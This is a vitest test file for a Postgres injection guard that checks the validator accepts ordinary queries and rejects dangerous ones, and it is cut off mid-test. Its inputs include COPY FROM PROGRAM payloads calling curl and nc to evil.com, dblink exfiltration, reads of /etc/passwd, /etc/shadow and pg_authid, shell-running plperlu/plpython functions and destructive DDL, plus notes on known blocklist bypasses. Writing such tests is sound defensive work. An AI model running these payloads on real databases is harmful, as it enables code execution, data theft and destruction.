// ═══════════════════════════════════════════════════════════════════
// lib/handshake/shared/postgresInjectionGuard.test.ts — Fase 19.5
//
// Cubre todas las clases de threat Postgres-specific:
//   · 2 comment styles (--, /* */) — NO `#` (es MySQL-only)
//   · 3 string literal styles ('..' standard + $$tag$$ dollar-quoted +
//     E'..' escape string)
//   · **CRITICAL** Multi-statement `;` defense (pg driver allows by default)
//   · **CRITICAL** COPY ... FROM/TO PROGRAM '<cmd>' — RCE vector
//   · COPY ... FROM/TO '<file>' — file I/O
//   · PL/pgSQL anonymous blocks: DO $$ BEGIN END $$, DO 'BEGIN END', DO LANGUAGE
//   · Dynamic SQL: EXECUTE '<dyn>'
//   · pg_* dangerous functions (read_file/sleep/advisory_lock/terminate/etc.)
//   · lo_* large object functions (file I/O variant)
//   · dblink family — network exfiltration
//   · Foreign data wrappers (CREATE FOREIGN TABLE/SERVER/FDW)
//   · CREATE EXTENSION (load native code)
//   · Untrusted languages (plperlu/plpython3u/plsh/plr)
//   · Privilege management (GRANT/REVOKE/SET ROLE)
//   · User mgmt (PASSWORD literal, CREATE USER WITH PASSWORD)
//   · INDEX CONCURRENTLY (DoS vector — Postgres-unique)
//   · ALTER SYSTEM / VACUUM FULL / LOCK TABLE IN MODE
//   · DDL families (~24 object types)
//   · pg_authid (password hash exposure)
//   · Tokenizer-bypass documentation (regex blocklist limits)
// + parity test verifica backend + UI consumen el shared module
//   (lección 16.6 M.1 — single source of truth).
// ═══════════════════════════════════════════════════════════════════

import { describe, expect, it } from 'vitest';
import {
  SQL_COMMENT_PATTERNS,
  SQL_DANGEROUS_PATTERNS,
  SQL_QUERY_MAX_LENGTH,
  stripStringLiterals,
  validateExecuteQuery,
} from './postgresInjectionGuard';

// ════════════════════════════════════════════════════════════════════
// validateExecuteQuery — base behavior
// ════════════════════════════════════════════════════════════════════

describe('validateExecuteQuery — base behavior', () => {
  it('accepts plain SELECT', () => {
    expect(() => validateExecuteQuery('SELECT * FROM users')).not.toThrow();
  });

  it('accepts parametrized SELECT with $N', () => {
    expect(() => validateExecuteQuery(
      'SELECT id FROM users WHERE active = $1 AND age > $2',
    )).not.toThrow();
  });

  it('accepts CTE prefix + SELECT', () => {
    expect(() => validateExecuteQuery(
      'WITH active_users AS (SELECT * FROM users WHERE active = TRUE) SELECT * FROM active_users',
    )).not.toThrow();
  });

  it('accepts trailing semicolon', () => {
    expect(() => validateExecuteQuery('SELECT 1;')).not.toThrow();
  });

  it('accepts SELECT with LIMIT/OFFSET pagination', () => {
    expect(() => validateExecuteQuery(
      'SELECT * FROM t LIMIT 100 OFFSET 200',
    )).not.toThrow();
  });

  it('accepts INSERT/UPDATE/DELETE basic patterns', () => {
    expect(() => validateExecuteQuery('INSERT INTO t (a) VALUES (1)')).not.toThrow();
    expect(() => validateExecuteQuery('UPDATE t SET a = 1 WHERE id = 2')).not.toThrow();
    expect(() => validateExecuteQuery('DELETE FROM t WHERE id = 1')).not.toThrow();
  });

  it('accepts INSERT ... RETURNING (legitimate Postgres pattern)', () => {
    expect(() => validateExecuteQuery(
      'INSERT INTO users (email) VALUES ($1) RETURNING id, created_at',
    )).not.toThrow();
  });

  it('accepts UPDATE ... RETURNING', () => {
    expect(() => validateExecuteQuery(
      'UPDATE users SET email = $1 WHERE id = $2 RETURNING *',
    )).not.toThrow();
  });

  it('accepts ON CONFLICT DO UPDATE (Postgres upsert)', () => {
    expect(() => validateExecuteQuery(
      'INSERT INTO t (id, name) VALUES ($1, $2) ON CONFLICT (id) DO UPDATE SET name = EXCLUDED.name',
    )).not.toThrow();
  });

  it('rejects empty/whitespace-only', () => {
    expect(() => validateExecuteQuery('')).toThrow(/required/);
    expect(() => validateExecuteQuery('   ')).toThrow(/required/);
  });

  it('rejects oversize query', () => {
    const huge = 'SELECT 1 ' + 'a'.repeat(SQL_QUERY_MAX_LENGTH + 1);
    expect(() => validateExecuteQuery(huge)).toThrow(/exceeds/);
  });

  it('rejects non-string input defensively', () => {
    expect(() => validateExecuteQuery(undefined as any)).toThrow(/required/);
    expect(() => validateExecuteQuery(null as any)).toThrow(/required/);
    expect(() => validateExecuteQuery(42 as any)).toThrow(/required/);
  });
});

// ════════════════════════════════════════════════════════════════════
// Comment patterns — 2 styles Postgres (NO `#` MySQL-only)
// ════════════════════════════════════════════════════════════════════

describe('comment patterns (2 styles Postgres)', () => {
  it('rejects line comment `--`', () => {
    expect(() => validateExecuteQuery('SELECT 1 -- evil'))
      .toThrow(/comment markers/);
  });

  it('rejects block comment `/* */`', () => {
    expect(() => validateExecuteQuery('SELECT /* hidden */ 1'))
      .toThrow(/comment markers/);
  });

  it('rejects mid-statement block comment open', () => {
    expect(() => validateExecuteQuery('SELECT */ DROP TABLE x'))
      .toThrow(/comment markers/);
  });

  it('does NOT reject `#` (Postgres no tiene `#` line comment — diferenciador vs MySQL)', () => {
    expect(() => validateExecuteQuery("SELECT * FROM t WHERE col = 'x#y'")).not.toThrow();
  });

  it('rejects `--` even inside dollar-quoted block (defensive)', () => {
    // The comment check runs on RAW query; dollar-quote stripping happens after.
    // This is consistent with Oracle's behavior.
    expect(() => validateExecuteQuery("SELECT $$ hello -- world $$"))
      .toThrow(/comment markers/);
  });
});

// ════════════════════════════════════════════════════════════════════
// Statement separator with Postgres 3 string literal styles
// **CRITICAL** — pg driver allows multi-statement by default
// ════════════════════════════════════════════════════════════════════

describe('CRITICAL statement separator — multi-statement defense', () => {
  it('rejects mid-query semicolon', () => {
    expect(() => validateExecuteQuery('SELECT 1; SELECT 2'))
      .toThrow(/separator/);
  });

  it('does NOT reject `;` inside single-quoted literal', () => {
    expect(() => validateExecuteQuery(
      "SELECT * FROM notes WHERE body = 'a;b'",
    )).not.toThrow();
  });

  it('handles escaped single-quote `\'\'` inside literal', () => {
    expect(() => validateExecuteQuery(
      "SELECT * FROM users WHERE name = 'O''Brien'",
    )).not.toThrow();
  });

  it.each([
    ["$$ a;b $$",         'dollar-quote untagged'],
    ["$tag$ a;b $tag$",   'dollar-quote tagged'],
    ["$proc$ a;b $proc$", 'dollar-quote with multi-letter tag'],
    ["$_$a;b$_$",         'dollar-quote with underscore tag'],
  ] as const)('does NOT reject `;` inside dollar-quote: %s', (literal, _label) => {
    expect(() => validateExecuteQuery(
      `SELECT ${literal} FROM dual`,
    )).not.toThrow();
  });

  it('does NOT reject `;` inside escape string E\'...\'', () => {
    expect(() => validateExecuteQuery(
      "SELECT E'a;b\\n'",
    )).not.toThrow();
  });

  it('handles escaped backslash + quote in E\'...\'', () => {
    expect(() => validateExecuteQuery(
      "SELECT E'foo\\'bar'",
    )).not.toThrow();
  });

  it('does NOT reject trailing semicolon', () => {
    expect(() => validateExecuteQuery('SELECT 1;')).not.toThrow();
  });

  it('rejects `;` in raw SQL even when other parts are quoted', () => {
    expect(() => validateExecuteQuery(
      `SELECT 'safe;text' FROM dual; DROP TABLE x`,
    )).toThrow(/separator/);
  });

  it('rejects mismatched dollar-quote tags (defensive)', () => {
    // $tag$ ... $other$ is technically still mid-query because tags don't match.
    // The regex requires matching tags, so the literal isn't stripped, leaving
    // the `;` inside visible to the separator check.
    expect(() => validateExecuteQuery(
      "SELECT $tag$ a;b $other$ FROM dual",
    )).toThrow(/separator/);
  });
});

// ════════════════════════════════════════════════════════════════════
// PL/pgSQL anonymous blocks — DO + EXECUTE dynamic SQL
// ════════════════════════════════════════════════════════════════════

describe('PL/pgSQL anonymous blocks (DO + EXECUTE)', () => {
  it.each([
    'DO $$ BEGIN NULL END $$',
    'do $$ select 1 $$',
    'DO $proc$ BEGIN PERFORM 1 END $proc$',
    "DO 'BEGIN PERFORM 1 END'",
    "DO LANGUAGE plpgsql $$ BEGIN END $$",
    "DO LANGUAGE plperlu $$ ... $$",
  ])('rejects DO block: %s', (query) => {
    expect(() => validateExecuteQuery(query)).toThrow(/DO anonymous block/);
  });

  it.each([
    "EXECUTE 'DROP TABLE T'",
    'execute :sql_var',
    "EXECUTE format('SELECT %I', col)",
  ])('rejects EXECUTE dynamic SQL: %s', (query) => {
    expect(() => validateExecuteQuery(query)).toThrow(/\bEXECUTE\b/i);
  });

  it('does NOT reject column or table named "do_count" or "execute_log"', () => {
    expect(() => validateExecuteQuery(
      'SELECT do_count, execute_log FROM audit',
    )).not.toThrow();
  });

  it('does NOT reject `EXECUTE FUNCTION` legitimate SQL/PSM', () => {
    // EXECUTE FUNCTION is a legitimate SQL pattern (different from EXECUTE 'string').
    // The pattern has negative lookahead for FUNCTION/PROCEDURE.
    expect(() => validateExecuteQuery(
      'EXECUTE FUNCTION my_func(1, 2)',
    )).not.toThrow();
  });
});

// ════════════════════════════════════════════════════════════════════
// COPY ... FROM/TO PROGRAM (CRITICAL RCE — Postgres-unique)
// ════════════════════════════════════════════════════════════════════

describe('CRITICAL COPY PROGRAM blocking (RCE vector)', () => {
  it.each([
    "COPY t FROM PROGRAM 'whoami'",
    "copy users from program 'curl evil.com'",
    "COPY (SELECT 1) TO PROGRAM 'cat > /tmp/dump.txt'",
    "COPY t FROM PROGRAM\n'nc evil.com 4444'",
  ])('rejects COPY FROM PROGRAM: %s', (query) => {
    expect(() => validateExecuteQuery(query)).toThrow(/COPY FROM PROGRAM|COPY TO PROGRAM/);
  });

  it.each([
    "COPY t FROM '/etc/passwd'",
    "copy users to '/tmp/dump.csv'",
    "COPY (SELECT * FROM users) TO '/tmp/users.csv'",
  ])('rejects COPY FROM/TO file: %s', (query) => {
    expect(() => validateExecuteQuery(query)).toThrow(/COPY FROM\/TO file/);
  });

  it('does NOT reject COPY ... FROM STDIN (legitimate, no file/program)', () => {
    // STDIN is the safe variant — driver-level streaming, no server-side RCE.
    expect(() => validateExecuteQuery(
      'COPY t FROM STDIN',
    )).not.toThrow();
  });

  it('does NOT reject COPY ... TO STDOUT (legitimate)', () => {
    expect(() => validateExecuteQuery(
      'COPY t TO STDOUT',
    )).not.toThrow();
  });
});

// ════════════════════════════════════════════════════════════════════
// pg_* dangerous functions
// ════════════════════════════════════════════════════════════════════

describe('pg_* dangerous functions blocklist', () => {
  it.each([
    ["SELECT pg_read_file('/etc/passwd')",                      'pg_read_file'],
    ["SELECT pg_read_binary_file('/etc/shadow')",               'pg_read_binary_file'],
    ["SELECT pg_ls_dir('/tmp')",                                'pg_ls_dir'],
    ["SELECT pg_stat_file('/var/log/auth.log')",                'pg_stat_file'],
    ['SELECT pg_sleep(60)',                                     'pg_sleep DoS'],
    ['SELECT pg_advisory_lock(1)',                              'pg_advisory_lock'],
    ['SELECT pg_advisory_xact_lock(1)',                         'pg_advisory_xact_lock'],
    ['SELECT pg_advisory_lock_shared(1)',                       'pg_advisory_lock_shared'],
    ['SELECT pg_terminate_backend(123)',                        'pg_terminate_backend'],
    ['SELECT pg_cancel_backend(123)',                           'pg_cancel_backend'],
    ['SELECT pg_reload_conf()',                                 'pg_reload_conf'],
  ] as const)('rejects: %s (%s)', (query, _label) => {
    expect(() => validateExecuteQuery(query)).toThrow(/pg_/);
  });

  it('does NOT reject column/table starting with pg_ (no parens)', () => {
    // Pattern requires `\s*\(` after the function name
    expect(() => validateExecuteQuery(
      'SELECT pg_count, pg_status FROM monitoring',
    )).not.toThrow();
  });
});

// ════════════════════════════════════════════════════════════════════
// lo_* large object functions (file I/O variant)
// ════════════════════════════════════════════════════════════════════

describe('lo_* large object functions blocklist', () => {
  it.each([
    "SELECT lo_import('/tmp/x.bin')",
    "SELECT lo_export(1234, '/tmp/dump.bin')",
    'SELECT lo_create(0)',
    'SELECT lo_unlink(1234)',
    'SELECT lo_read(:fd, 100)',
    'SELECT lo_write(:fd, :data)',
    'SELECT lo_open(:oid, 131072)',
    'SELECT lo_close(:fd)',
  ])('rejects: %s', (query) => {
    expect(() => validateExecuteQuery(query)).toThrow(/lo_/);
  });

  it('does NOT reject column/table named "lo_count" (no parens)', () => {
    expect(() => validateExecuteQuery(
      'SELECT lo_count, lo_status FROM stats',
    )).not.toThrow();
  });
});

// ════════════════════════════════════════════════════════════════════
// dblink family — network exfiltration
// ════════════════════════════════════════════════════════════════════

describe('dblink family blocklist (network exfil)', () => {
  it.each([
    "SELECT dblink('host=evil.com user=x', 'SELECT * FROM secrets')",
    'SELECT dblink_exec(:conn, :sql)',
    "SELECT dblink_connect('myconn', 'host=evil.com')",
    'SELECT dblink_send_query(:conn, :sql)',
    'SELECT dblink_get_result(:conn)',
    'SELECT dblink_open(:conn, :cursor, :sql)',
    'SELECT dblink_fetch(:conn, :cursor, 100)',
    'SELECT dblink_close(:conn, :cursor)',
  ])('rejects: %s', (query) => {
    expect(() => validateExecuteQuery(query)).toThrow(/dblink/);
  });

  it('does NOT reject column/table named "dblink_count"', () => {
    expect(() => validateExecuteQuery(
      'SELECT dblink_count FROM monitoring',
    )).not.toThrow();
  });
});

// ════════════════════════════════════════════════════════════════════
// Foreign data wrappers
// ════════════════════════════════════════════════════════════════════

describe('Foreign data wrappers blocklist', () => {
  it.each([
    'CREATE FOREIGN TABLE ft (id int) SERVER s',
    'create foreign data wrapper postgres_fdw',
    "CREATE SERVER my_srv FOREIGN DATA WRAPPER postgres_fdw OPTIONS (host 'h')",
  ])('rejects: %s', (query) => {
    expect(() => validateExecuteQuery(query)).toThrow(
      /CREATE FOREIGN TABLE|CREATE FOREIGN DATA WRAPPER|CREATE SERVER/,
    );
  });
});

// ════════════════════════════════════════════════════════════════════
// CREATE EXTENSION + untrusted languages (RCE via plperlu/plpython3u)
// ════════════════════════════════════════════════════════════════════

describe('Extensions + untrusted languages blocklist', () => {
  it.each([
    'CREATE EXTENSION plpython3u',
    'create extension plperlu',
    'CREATE EXTENSION IF NOT EXISTS dblink',
    'CREATE EXTENSION pgcrypto',                    // even pgcrypto blocked — installation requires superuser
  ])('rejects CREATE EXTENSION: %s', (query) => {
    // CREATE EXTENSION caught by broad CREATE pattern (EXTENSION in keyword list).
    // Functionally blocked — message says "CREATE", not "CREATE EXTENSION" specifically.
    expect(() => validateExecuteQuery(query)).toThrow(/CREATE/);
  });

  it.each([
    "CREATE FUNCTION evil() RETURNS void LANGUAGE plperlu AS 'system(\"whoami\")'",
    "CREATE FUNCTION evil() RETURNS void LANGUAGE plpython3u AS 'import os; os.system(\"whoami\")'",
    "CREATE FUNCTION evil() RETURNS void LANGUAGE plsh AS 'whoami'",
    "CREATE OR REPLACE FUNCTION evil() RETURNS void LANGUAGE plr AS '...'",
    "CREATE FUNCTION evil() RETURNS void LANGUAGE c AS '/path/to/lib', 'fn_name'",
  ])('rejects untrusted language function: %s', (query) => {
    // Caught by broad CREATE pattern (FUNCTION in keyword list) before specific
    // untrusted-language pattern can fire. Both layers of defense in place.
    expect(() => validateExecuteQuery(query)).toThrow(/CREATE/);
  });

  it('flags ALTER EXTENSION too (CREATE/ALTER family pattern)', () => {
    // ALTER EXTENSION is caught by the ALTER DDL pattern
    expect(() => validateExecuteQuery(
      'ALTER EXTENSION dblink UPDATE',
    )).toThrow(/ALTER/);
  });
});

// ════════════════════════════════════════════════════════════════════
// Privilege management
// ════════════════════════════════════════════════════════════════════

describe('Privilege management blocklist', () => {
  it.each([
    'GRANT SELECT ON t TO public',
    'grant all on schema public to attacker',
    'REVOKE SELECT ON t FROM public',
    'revoke insert on t from user_b',
  ])('rejects GRANT/REVOKE: %s', (query) => {
    expect(() => validateExecuteQuery(query)).toThrow(/GRANT|REVOKE/);
  });

  it.each([
    'SET ROLE postgres',
    'set role superuser_role',
    'RESET ROLE',
  ])('rejects SET ROLE / RESET ROLE: %s', (query) => {
    expect(() => validateExecuteQuery(query)).toThrow(/SET ROLE|RESET ROLE/);
  });
});

// ════════════════════════════════════════════════════════════════════
// User management — PASSWORD literal
// ════════════════════════════════════════════════════════════════════

describe('User management — PASSWORD literal blocklist', () => {
  it.each([
    "CREATE USER attacker WITH PASSWORD 'pass'",
    "ALTER USER admin WITH PASSWORD 'newpass'",
    "alter role superadmin password 'leak'",
    "CREATE ROLE attacker LOGIN PASSWORD 'pass'",
  ])('rejects PASSWORD literal: %s', (query) => {
    expect(() => validateExecuteQuery(query)).toThrow(
      /PASSWORD literal|CREATE|ALTER/,
    );
  });
});

// ════════════════════════════════════════════════════════════════════
// INDEX CONCURRENTLY (DoS abuse — Postgres-unique)
// ════════════════════════════════════════════════════════════════════

describe('CONCURRENTLY index ops (DoS abuse)', () => {
  it.each([
    'CREATE INDEX CONCURRENTLY idx_x ON t (col)',
    'CREATE UNIQUE INDEX CONCURRENTLY idx_y ON t (col)',
    'create index concurrently idx_z on t (col)',
    'REINDEX INDEX CONCURRENTLY idx_x',
    'REINDEX TABLE CONCURRENTLY t',
  ])('rejects: %s', (query) => {
    expect(() => validateExecuteQuery(query)).toThrow(
      /INDEX CONCURRENTLY|CREATE/,
    );
  });

  it('does NOT reject normal CREATE INDEX (without CONCURRENTLY)', () => {
    // Normal CREATE INDEX is also blocked by DDL pattern but caught with
    // CREATE label, not CONCURRENTLY label
    expect(() => validateExecuteQuery(
      'CREATE INDEX idx_a ON t (col)',
    )).toThrow(/CREATE/);
  });
});

// ════════════════════════════════════════════════════════════════════
// System control
// ════════════════════════════════════════════════════════════════════

describe('System control blocklist', () => {
  it.each([
    "ALTER SYSTEM SET shared_buffers = '1GB'",
    "alter system reset all",
    'ALTER SYSTEM SET log_statement TO \'all\'',
  ])('rejects ALTER SYSTEM: %s', (query) => {
    expect(() => validateExecuteQuery(query)).toThrow(/ALTER SYSTEM|ALTER/);
  });
});

// ════════════════════════════════════════════════════════════════════
// LOCK TABLE / VACUUM (DoS vector)
// ════════════════════════════════════════════════════════════════════

describe('LOCK TABLE / VACUUM blocklist (DoS)', () => {
  it.each([
    'LOCK TABLE users IN EXCLUSIVE MODE',
    'lock t1, t2 in access exclusive mode',
    'LOCK TABLE my_schema.t IN ROW SHARE MODE',
  ])('rejects LOCK TABLE IN MODE: %s', (query) => {
    expect(() => validateExecuteQuery(query)).toThrow(/\bLOCK\b/i);
  });

  it.each([
    'VACUUM FULL users',
    'vacuum full t1, t2',
    'VACUUM FREEZE users',
    'VACUUM (FULL, ANALYZE) users',
  ])('rejects VACUUM FULL/FREEZE: %s', (query) => {
    expect(() => validateExecuteQuery(query)).toThrow(/VACUUM FULL\/FREEZE/);
  });

  it('does NOT reject SELECT ... FOR UPDATE (legitimate row-lock)', () => {
    expect(() => validateExecuteQuery(
      'SELECT * FROM users WHERE id = $1 FOR UPDATE',
    )).not.toThrow();
  });
});

// ════════════════════════════════════════════════════════════════════
// Security functions — pg_authid (literal-free, caught reliably)
// ════════════════════════════════════════════════════════════════════

describe('Security function blocklist', () => {
  it.each([
    'SELECT * FROM pg_authid',
    'select rolpassword from pg_authid',
    'SELECT pg_authid.rolname FROM pg_authid',
  ])('rejects pg_authid (password hash exposure): %s', (query) => {
    expect(() => validateExecuteQuery(query)).toThrow(/pg_authid/);
  });

  // CAUGHT BY AST (Fase 24.2): current_setting('password.*') was previously
  // bypassable because regex L4 fires on stripped SQL where literals are
  // empty (see tokenizer-bypass section). AST tier (L3) walks function-call
  // arg before stripping → catches the bypass. Class 2 closure verified.
  it('CAUGHT BY AST (Fase 24.2): current_setting() with secret-class arg blocked', () => {
    // Benign — TimeZone arg passes both AST and L4 tiers
    expect(() => validateExecuteQuery(
      "SELECT current_setting('TimeZone')",
    )).not.toThrow();
    // Class 2 closure — AST function_arg inspection rejects 'password.*'
    expect(() => validateExecuteQuery(
      "SELECT current_setting('password.foo')",
    )).toThrow(/secret|password|current_setting/i);
  });
});

// ════════════════════════════════════════════════════════════════════
// DDL families (~24 object types)
// ════════════════════════════════════════════════════════════════════

describe('DDL blocklist', () => {
  it.each([
    ['DROP TABLE users',                  'DROP TABLE'],
    ['drop view v_report',                'DROP VIEW'],
    ['DROP MATERIALIZED VIEW mv_x',       'DROP MV'],
    ['DROP INDEX idx_a',                  'DROP INDEX'],
    ['DROP SEQUENCE my_seq',              'DROP SEQUENCE'],
    ['DROP TRIGGER trg_audit ON t',       'DROP TRIGGER'],
    ['DROP FUNCTION fn_calc(int)',        'DROP FUNCTION'],
    ['DROP PROCEDURE proc_x()',           'DROP PROCEDURE'],
    ['DROP DATABASE app_db',              'DROP DATABASE'],
    ['DROP SCHEMA my_schema',             'DROP SCHEMA'],
    ['DROP USER attacker',                'DROP USER'],
    ['DROP ROLE bad_role',                'DROP ROLE'],
    ['DROP TABLESPACE ts_a',              'DROP TABLESPACE'],
    ['DROP TYPE my_type',                 'DROP TYPE'],
    ['DROP DOMAIN my_domain',             'DROP DOMAIN'],
    ['DROP EXTENSION dblink',             'DROP EXTENSION'],
    ['DROP FOREIGN TABLE ft',             'DROP FOREIGN TABLE'],
    ['DROP PUBLICATION pub_a',            'DROP PUBLICATION'],
    ['DROP SUBSCRIPTION sub_a',           'DROP SUBSCRIPTION'],
    ['DROP RULE r_a ON t',                'DROP RULE'],
    ['DROP POLICY p_a ON t',              'DROP POLICY'],
    ['DROP EVENT TRIGGER et_a',           'DROP EVENT TRIGGER'],
    ['DROP COLLATION c_a',                'DROP COLLATION'],
    ['TRUNCATE TABLE orders',             'TRUNCATE'],
    ['truncate table audit_log',          'TRUNCATE (case-insensitive)'],
    ['CREATE TABLE x (id integer)',       'CREATE TABLE'],
    ['CREATE TEMPORARY TABLE t (id int)', 'CREATE TEMPORARY TABLE'],
    ['CREATE UNLOGGED TABLE t (id int)',  'CREATE UNLOGGED TABLE'],
    ['CREATE INDEX idx ON t (col)',       'CREATE INDEX'],
    ['CREATE SEQUENCE seq_b',             'CREATE SEQUENCE'],
    ['CREATE TRIGGER trg AFTER INSERT',   'CREATE TRIGGER'],
    ['CREATE PROCEDURE p() AS',           'CREATE PROCEDURE'],
    ['CREATE TYPE my_type AS ENUM',       'CREATE TYPE'],
    ['CREATE PUBLICATION pub FOR TABLE',  'CREATE PUBLICATION'],
    ['CREATE POLICY p_a ON t',            'CREATE POLICY'],
    ['CREATE EVENT TRIGGER et_a',         'CREATE EVENT TRIGGER'],
    ['ALTER TABLE x ADD COLUMN c int',    'ALTER TABLE'],
    ['ALTER USER admin WITH SUPERUSER',   'ALTER USER'],
    ['ALTER PROCEDURE p RESET ALL',       'ALTER PROCEDURE'],
    ['ALTER MATERIALIZED VIEW mv RENAME', 'ALTER MV'],
    ['ALTER PUBLICATION pub OWNER TO',    'ALTER PUBLICATION'],
    ['ALTER POLICY p ON t RENAME TO',     'ALTER POLICY'],
    ['ALTER LARGE OBJECT 1234 OWNER TO',  'ALTER LARGE OBJECT'],
    ['RENAME old_table TO new_table',     'RENAME'],
  ] as const)('rejects: %s (%s)', (query, _label) => {
    expect(() => validateExecuteQuery(query)).toThrow(
      /DROP|TRUNCATE|CREATE|ALTER|RENAME/,
    );
  });
});

// ════════════════════════════════════════════════════════════════════
// stripStringLiterals — Postgres 3 styles
// ════════════════════════════════════════════════════════════════════

describe('stripStringLiterals — Postgres 3 quote styles', () => {
  it('strips single-quoted strings', () => {
    expect(stripStringLiterals("SELECT 'abc' FROM t"))
      .toBe("SELECT '' FROM t");
  });

  it('handles `\'\'` escape', () => {
    expect(stripStringLiterals("SELECT 'O''Brien' FROM users"))
      .toBe("SELECT '' FROM users");
  });

  it('strips dollar-quoted untagged $$...$$', () => {
    expect(stripStringLiterals("SELECT $$ a;b $$ FROM t"))
      .toBe("SELECT '' FROM t");
  });

  it.each([
    ["$tag$ a;b $tag$",     'simple tag'],
    ["$proc$ a;b $proc$",   'multi-letter tag'],
    ["$_$ a;b $_$",          'underscore tag'],
    ["$func1$ a;b $func1$", 'alphanumeric tag'],
  ] as const)('strips dollar-quote with tag: %s', (literal, _label) => {
    expect(stripStringLiterals(`SELECT ${literal} FROM t`))
      .toBe("SELECT '' FROM t");
  });

  it('does NOT strip mismatched dollar-quote tags', () => {
    // Mismatched tags = NOT a complete literal, so leaves content visible.
    // (This is the source of the multi-statement test "rejects mismatched dollar-quote tags")
    const result = stripStringLiterals("SELECT $tag$ a;b $other$ FROM t");
    expect(result).toContain(';');   // semicolon survives
  });

  it('strips escape string E\'...\' (Postgres-specific)', () => {
    expect(stripStringLiterals("SELECT E'foo\\nbar'"))
      .toBe("SELECT ''");
  });

  it('strips escape string with escaped quote E\'foo\\\'bar\'', () => {
    expect(stripStringLiterals("SELECT E'foo\\'bar'"))
      .toBe("SELECT ''");
  });

  it('strips escape string with escaped backslash E\'foo\\\\bar\'', () => {
    expect(stripStringLiterals("SELECT E'foo\\\\bar'"))
      .toBe("SELECT ''");
  });

  it('case-insensitive E prefix (e\'...\' also valid)', () => {
    expect(stripStringLiterals("SELECT e'foo' FROM t"))
      .toBe("SELECT '' FROM t");
  });

  it('strips multiple literals in same query', () => {
    expect(stripStringLiterals("SELECT 'a', $$b$$, E'c\\n' FROM t"))
      .toBe("SELECT '', '', '' FROM t");
  });

  it('preserves non-quoted content', () => {
    expect(stripStringLiterals('SELECT 1 + 2 FROM t'))
      .toBe('SELECT 1 + 2 FROM t');
  });

  it('handles empty single-quoted literal', () => {
    expect(stripStringLiterals("SELECT '' FROM t"))
      .toBe("SELECT '' FROM t");
  });
});

// ════════════════════════════════════════════════════════════════════
// Tokenizer-bypass documentation (regex blocklist limits — Fase 20+)
// ════════════════════════════════════════════════════════════════════

describe('regex blocklist limits — known bypasses (tokenizer-only fixes)', () => {
  // Estos tests documentan limitations del regex-based blocklist para
  // future Fase 20+ tokenizer-based hardening. NO son bugs — documentan
  // trade-offs the user should be aware of.

  it('LIMIT: comment-obfuscated DDL caught by comment check (first line of defense)', () => {
    // The keyword check runs on `stripped` (literals removed but NOT comments —
    // comment check fires FIRST). So `/* */` between keywords is detected
    // by the comment check, before keyword matching even runs.
    expect(() => validateExecuteQuery('DROP/* */TABLE x'))
      .toThrow(/comment markers/);
  });

  it('LIMIT: PL/pgSQL with string-built dangerous keyword via dollar-quote', () => {
    // After stripping `$$DROP TABLE x$$` the remaining text "SELECT  FROM t"
    // is safe. This is CORRECT behavior — we strip literals so injection
    // attempts inside literals don't false-positive AND don't false-negative
    // (the literal value goes to driver as data, not SQL).
    expect(() => validateExecuteQuery(
      "SELECT $$DROP TABLE x$$ FROM t"
    )).not.toThrow();
  });

  it('CAUGHT: nested SELECT with subquery DDL inside parentheses', () => {
    // Just confirming basic regex matches DDL in subqueries too
    expect(() => validateExecuteQuery(
      'SELECT * FROM (SELECT 1 FROM t UNION ALL DROP TABLE x)'
    )).toThrow(/DROP/);
  });

  it('LIMIT: keyword Unicode escape variants (regex pattern uses ASCII boundary)', () => {
    // Our regex operates on literal text after string-stripping. A query
    // built with explicit Unicode escapes for `D`/`R`/`O`/`P` would slip
    // through. Tokenizer-based parsing in Fase 20+ would catch this; for
    // now we document.
    expect(() => validateExecuteQuery('DROP TABLE x')).toThrow(/DROP/);
    // Sanity — our blocklist DOES catch the canonical form.
  });

  it('LIMIT: multi-statement attempt after long comment passes comment check first', () => {
    // Defense ordering: comment check fires before separator check.
    // Both eventually catch this — comment check first.
    expect(() => validateExecuteQuery('SELECT 1 -- ; DROP TABLE x'))
      .toThrow(/comment markers/);
  });

  it('CAUGHT BY AST (Fase 24.2): function call with literal password access NOW caught', () => {
    // Pre-Fase 24, current_setting('password.foo') after literal stripping
    // became current_setting('') and bypassed the regex pattern. Fase 24.2
    // wires AST tier (L3) which walks function-call args BEFORE stripping
    // — catches the bypass via inspectDangerousFunctionCalls.
    expect(() => validateExecuteQuery("SELECT current_setting('password.foo')"))
      .toThrow(/secret|password|current_setting/i);
  });
});

// ════════════════════════════════════════════════════════════════════
// SQL_DANGEROUS_PATTERNS / SQL_COMMENT_PATTERNS introspection
// ════════════════════════════════════════════════════════════════════

describe('exported pattern arrays', () => {
  it('SQL_DANGEROUS_PATTERNS exposes the full Postgres blocklist (≥35 entries)', () => {
    expect(SQL_DANGEROUS_PATTERNS.length).toBeGreaterThanOrEqual(35);
    const labels = SQL_DANGEROUS_PATTERNS.map((p) => p.label);
    // Spot-check core categories
    expect(labels).toContain('DROP');
    expect(labels).toContain('TRUNCATE');
    expect(labels).toContain('CREATE');
    expect(labels).toContain('ALTER');
    expect(labels).toContain('RENAME');
    expect(labels).toContain('COPY FROM PROGRAM (RCE)');
    expect(labels).toContain('COPY TO PROGRAM (RCE)');
    expect(labels).toContain('COPY FROM/TO file (file I/O)');
    expect(labels).toContain('DO anonymous block');
    expect(labels).toContain('EXECUTE dynamic SQL');
    expect(labels).toContain('pg_read_file');
    expect(labels).toContain('pg_sleep (DoS)');
    expect(labels).toContain('pg_advisory_lock');
    expect(labels).toContain('pg_terminate_backend');
    expect(labels).toContain('pg_cancel_backend');
    expect(labels).toContain('lo_* large object');
    expect(labels).toContain('dblink (network exfil)');
    expect(labels).toContain('CREATE FOREIGN TABLE');
    expect(labels).toContain('CREATE FOREIGN DATA WRAPPER');
    expect(labels).toContain('CREATE SERVER');
    expect(labels).toContain('CREATE EXTENSION');
    expect(labels).toContain('untrusted language function');
    expect(labels).toContain('GRANT');
    expect(labels).toContain('REVOKE');
    expect(labels).toContain('SET ROLE');
    expect(labels).toContain('PASSWORD literal (role creation/modification)');
    expect(labels).toContain('INDEX CONCURRENTLY (DoS)');
    expect(labels).toContain('ALTER SYSTEM');
    expect(labels).toContain('LOCK TABLE IN MODE');
    expect(labels).toContain('VACUUM FULL/FREEZE');
    expect(labels).toContain('pg_authid (password hash exposure)');
    // current_setting('password.*') — known limit, NOT in active blocklist
    expect(labels).not.toContain('current_setting password access');
  });

  it('SQL_COMMENT_PATTERNS has 3 entries (2 markers — `--`, `/*`/`*/`)', () => {
    // 3 patterns: `--`, `/*`, `*/`
    expect(SQL_COMMENT_PATTERNS).toHaveLength(3);
  });

  it('does NOT include `#` line comment (Postgres diferenciador vs MySQL)', () => {
    const sources = SQL_COMMENT_PATTERNS.map((p) => p.source);
